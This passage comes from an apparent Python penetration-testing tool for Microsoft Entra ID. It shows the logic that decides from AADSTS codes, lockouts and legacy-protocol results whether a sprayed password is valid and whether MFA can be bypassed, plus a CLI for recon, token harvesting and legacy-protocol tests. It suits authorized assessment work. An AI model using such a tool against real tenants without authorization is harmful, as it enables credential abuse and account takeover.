      legacy_accepted  - legacy protocols that accepted the password
      preflight_codes  - AADSTS code(s) of the first/preflight attempt
    """
    results = data.get("results") or []
    legacy = data.get("legacy") or []

    statuses = [r.get("status") for r in results]
    codes = [r.get("code") for r in results if r.get("code") and r.get("code") != "-"]

    has_valid_signal = any(s in ("TOKEN", "MFA", "BLOCKED") for s in statuses)
    # An issued token is unforgeable proof of a valid password AND a real MFA bypass;
    # it overrides every other signal (including the per-client legacy policy).
    has_token = any(s == "TOKEN" for s in statuses)
    # Smart lockout (AADSTS50053) that develops DURING the test, AFTER the preflight
    # gate passed. This is consulted ONLY under the --legacy-authoritative policy,
    # where the OAuth valid signal is distrusted: for such a client a run that looks
    # valid but then locks out was most likely failing on wrong passwords (a correct
    # password is answered with MFA/CA, which does not increment smart lockout). For
    # a NORMAL client the OAuth valid signal is trusted and a later lockout is a
    # pre-existing/concurrent lock (e.g. from the spray itself), NOT an invalid
    # credential — see the default branch below. A lockout on the preflight itself is
    # pre-existing (ambiguous), so it never counts here.
    preflight_passed = bool(statuses) and statuses[0] in ("TOKEN", "MFA", "BLOCKED")
    lockout_invalid = (
        preflight_passed
        and not has_token
        and (any(r.get("code") == "AADSTS50053" for r in results)
             or "50053" in str(data.get("aborted", "")))
    )
    # Rule: if this verification concludes the credential is INVALID (a wrong
    # password / unknown-user signal, whether in the preflight or any later
    # attempt), the record is automatically a false positive. A BAD status from an
    # expired/disabled account — or a pre-existing lockout at the preflight — is NOT
    # invalid (the password is correct); a run with no conclusive signal at all stays
    # inconclusive (neither valid nor false positive) rather than being wrongly flagged.
    invalid_oauth = any(r.get("code") in INVALID_CREDENTIAL_CODES for r in results)
    # A legacy protocol (EWS/Autodiscover/ActiveSync/SMTP/IMAP/POP) that ACCEPTED the
    # login (status OK) is positive proof the password is valid (and is itself a
    # legacy MFA bypass).
    legacy_valid = any(l.get("status") == "OK" for l in legacy)
    # The one legacy signal that unambiguously proves the credential WRONG: Exchange
    # Online SMTP AUTH rejecting the login as a genuine bad password (enhanced status
    # 5.7.3, or 5.7.139 "credentials were incorrect"). Every other SMTP 5.7.139
    # variant is an account- or policy-level problem (account disabled/blocked,
    # SMTP AUTH turned off, Conditional Access), and IMAP/POP "basic authentication
    # is disabled" and EWS/EAS HTTP 401 mean the protocol is disabled, NOT that the
    # password is wrong — so they stay inconclusive. See classify_smtp_denial. In the
    # default policy this is only trusted when OAuth gave no valid signal (OAuth wins
    # over an ambiguous legacy rejection).
    legacy_invalid = any(
        str(l.get("protocol", "")).upper().startswith("SMTP")
        and l.get("status") == "DENIED"
        and classify_smtp_denial(l.get("detail", ""))[0] == "wrong_password"
        for l in legacy
    )
    # Per-client policy (--legacy-authoritative): some tenants return a misleading
    # OAuth signal (e.g. AADSTS50076 even for a wrong password), while their legacy
    # protocols report credential validity correctly. For such a client, trust the
    # legacy outcome over OAuth to decide validity — but ONLY when no token was
    # issued, since an issued token is unforgeable proof and always wins. When the
    # legacy protocols are inconclusive (all disabled, or none ran) fall back to the
    # default OAuth-wins logic.
    legacy_authoritative = bool(data.get("legacy_authoritative"))
    if legacy_authoritative and not has_token:
        # This client's OAuth verdict is unreliable (e.g. AADSTS50076 even for a
        # wrong password), so DON'T trust the OAuth valid signal. Decide from the
        # legacy protocols, and — only for this policy — from a smart lockout that
        # developed after the gate passed. Fall back to OAuth only when there is no
        # reliable signal either way.
        if legacy_valid:
            false_positive, credential_valid = False, True
        elif legacy_invalid or lockout_invalid:
            false_positive, credential_valid = True, False
        else:
            false_positive = invalid_oauth
            credential_valid = has_valid_signal and not false_positive
    else:
        # Default policy: a genuine OAuth valid signal (an issued token, MFA
        # required, or a CA block) is returned only AFTER the password is accepted,
        # so it PROVES the credential valid and wins. A smart lockout that shows up
        # later in the same run is a pre-existing/concurrent lock (e.g. from the
        # spray itself), NOT proof of a wrong password, so it does not flip the
        # verdict — this is exactly the "valid credential, covered by CA" case we
        # still want to evaluate for an MFA/CA bypass. Only a genuine wrong-password
        # signal (an invalid AADSTS code, or a wrong-password legacy rejection when
        # no valid signal exists) makes it a false positive.
        false_positive = invalid_oauth or (legacy_invalid and not has_valid_signal)
        credential_valid = has_valid_signal and not false_positive

    token_gaps = [
        {"resource": r.get("resource"), "client": r.get("client"), "target": r.get("target")}
        for r in results
        if r.get("status") == "TOKEN"
    ]
    legacy_accepted = [
        {"protocol": l.get("protocol"), "detail": l.get("detail")}
        for l in legacy
        if l.get("status") == "OK"
    ]
    mfa_bypass = credential_valid and (bool(token_gaps) or bool(legacy_accepted))

    return {
        "false_positive": false_positive,
        "credential_valid": credential_valid,
        "mfa_bypass": mfa_bypass,
        "token_gaps": token_gaps,
        "legacy_accepted": legacy_accepted,
        "preflight_codes": codes[:1],
    }


def print_verdict(v):
    """Print the verdict as a clearly-parseable block for the execution log."""
    print("\n[VERDICT]")
    print("    false_positive   : {}".format("YES" if v["false_positive"] else "no"))
    print("    credential_valid : {}".format("YES" if v["credential_valid"] else "no"))
    print("    mfa_bypass       : {}".format("YES" if v["mfa_bypass"] else "no"))
    if v["token_gaps"]:
        labels = []
        for g in v["token_gaps"]:
            lab = g.get("resource") or g.get("target") or "?"
            if g.get("client"):
                lab += " ({})".format(g["client"])
            labels.append(lab)
        print("    token w/o MFA    : {}".format(", ".join(labels)))
    if v["legacy_accepted"]:
        print("    legacy accepted  : {}".format(
            ", ".join(l.get("protocol", "?") for l in v["legacy_accepted"])))
    if v["mfa_bypass"]:
        print("\n[!!] MFA BYPASS CONFIRMED: the password was accepted without completing MFA.")
    elif v["false_positive"]:
        print("\n[!] FALSE POSITIVE: the credential is invalid (wrong password or nonexistent user).")


def write_report(path, data):
    data = dict(data)
    data["generated_at"] = now_utc()
    data["verdict"] = compute_verdict(data)
    with open(os.path.expanduser(path), "w", encoding="utf-8") as fh:
        json.dump(data, fh, indent=2, ensure_ascii=False)
    print("\n[*] JSON report saved to {}".format(path))
    print_verdict(data["verdict"])


KNOWN_CMDS = {"recon", "matrix", "legacy", "devicecode", "spo", "check-all"}


def main():
    argv = sys.argv[1:]
    # allow the short form:  script --check-all --tenant X --user Y
    if "--check-all" in argv:
        argv = [a for a in argv if a != "--check-all"]
        if KNOWN_CMDS & set(argv):
            sys.exit("Use --check-all on its own, without a subcommand.")
        argv = ["check-all"] + argv

    parser = argparse.ArgumentParser(description="MFA/CA gap matrix on Entra ID (authorized use).")
    sub = parser.add_subparsers(dest="cmd", required=True)

    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--tenant", help="domain or tenant id (default: domain of --user)")
    common.add_argument("--user", help="user UPN")
    common.add_argument("--timeout", type=int, default=20)
    common.add_argument("--delay", type=float, default=3.0, help="seconds between requests (default 3)")
    common.add_argument("--client-id", default=DEFAULT_CLIENT)
    common.add_argument("--sharepoint-host", help="e.g. contoso.sharepoint.com")
    common.add_argument("--report", help="save a JSON report (no password/token)")
    common.add_argument("--skip-preflight", action="store_true",
                        help="skip the initial password validation (lockout risk)")
    common.add_argument("--no-azmap", action="store_true",
                        help="do not query azmap.dev (OPSEC: avoids sending the domain to a third party)")

    p_recon = sub.add_parser("recon", parents=[common], help="public recon of the tenant")
    p_recon.add_argument("--related", action="store_true", help="list all related domains")
    p_recon.set_defaults(func=cmd_recon)

    p_matrix = sub.add_parser("matrix", parents=[common], help="token matrix per resource")
    p_matrix.add_argument("--probe", action="store_true", help="do read-only GETs with the tokens")
    p_matrix.add_argument("--extended", action="store_true", help="include Teams/ASM/Outlook REST")
    p_matrix.add_argument("--only", help="list of keys: graph,arm,aadgraph,sharepoint,...")
    p_matrix.add_argument("--save-tokens", help="write tokens to JSON 0600 (delete afterwards)")
    p_matrix.add_argument("--dry-run", action="store_true", help="only list the resources")
    p_matrix.set_defaults(func=cmd_matrix)

    p_legacy = sub.add_parser("legacy", parents=[common], help="legacy protocols")
    p_legacy.set_defaults(func=cmd_legacy)

    p_dc = sub.add_parser("devicecode", parents=[common], help="device code flow")
    p_dc.add_argument("--resource", help="resource key (graph, arm, ...) or full scope")
    p_dc.set_defaults(func=cmd_devicecode)

    p_spo = sub.add_parser("spo", parents=[common], help="host discovery + SharePoint tests")
    p_spo.add_argument("--onedrive", action="store_true", help="also test OneDrive (<prefix>-my)")
    p_spo.set_defaults(func=cmd_spo)

    p_all = sub.add_parser("check-all", parents=[common],
                           help="run all phases (client-ids, resources, v1, legacy)")
    p_all.add_argument("--probe", action="store_true", help="read-only probes with the obtained tokens")
    p_all.add_argument("--save-tokens", help="write tokens to JSON 0600 (delete afterwards)")
    p_all.add_argument("--max-requests", type=int, default=220,
                       help="token request cap (default 220)")
    p_all.add_argument("--client-ids", help="additional client-ids, comma-separated")
    p_all.add_argument("--skip-legacy", action="store_true", help="do not test legacy protocols")
    p_all.add_argument("--devicecode", action="store_true", help="include a device code flow")
    p_all.add_argument("--dry-run", action="store_true", help="show the plan without sending requests")
    p_all.add_argument("--legacy-authoritative", action="store_true",
                       help="trust the legacy protocols (not OAuth) to decide whether the "
                            "credential is valid; only when no token was issued")
    p_all.set_defaults(func=cmd_check_all)

    args = parser.parse_args(argv)
    if not getattr(args, "tenant", None):
        if getattr(args, "user", None) and "@" in args.user:
            args.tenant = args.user.split("@", 1)[1]
        else:
            parser.error("provide --tenant <domain|tenant-id> or --user <upn>")
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
